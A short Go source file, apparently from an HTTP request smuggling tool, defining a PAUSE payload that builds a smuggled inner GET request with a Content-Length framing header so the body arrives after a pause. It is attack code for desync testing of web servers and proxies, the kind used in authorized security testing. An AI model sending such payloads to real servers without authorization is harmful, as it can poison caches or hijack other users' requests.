package payloads

import (
	"fmt"

	"github.com/R0X4R/smuggler/pkg"
)

// PAUSE splits a request in two so the body arrives after the pause.
func PAUSE(t *pkg.Target, headers []string, missing string) ([]byte, []byte) {
	body := []byte(fmt.Sprintf("GET %s HTTP/1.1\r\nHost: %s\r\nX-Ignore: x\r\n\r\n", missing, t.HostHeader))
	framing := fmt.Sprintf("Content-Length: %d\r\n", len(body))
	return []byte(head(t, headers, framing)), body
}
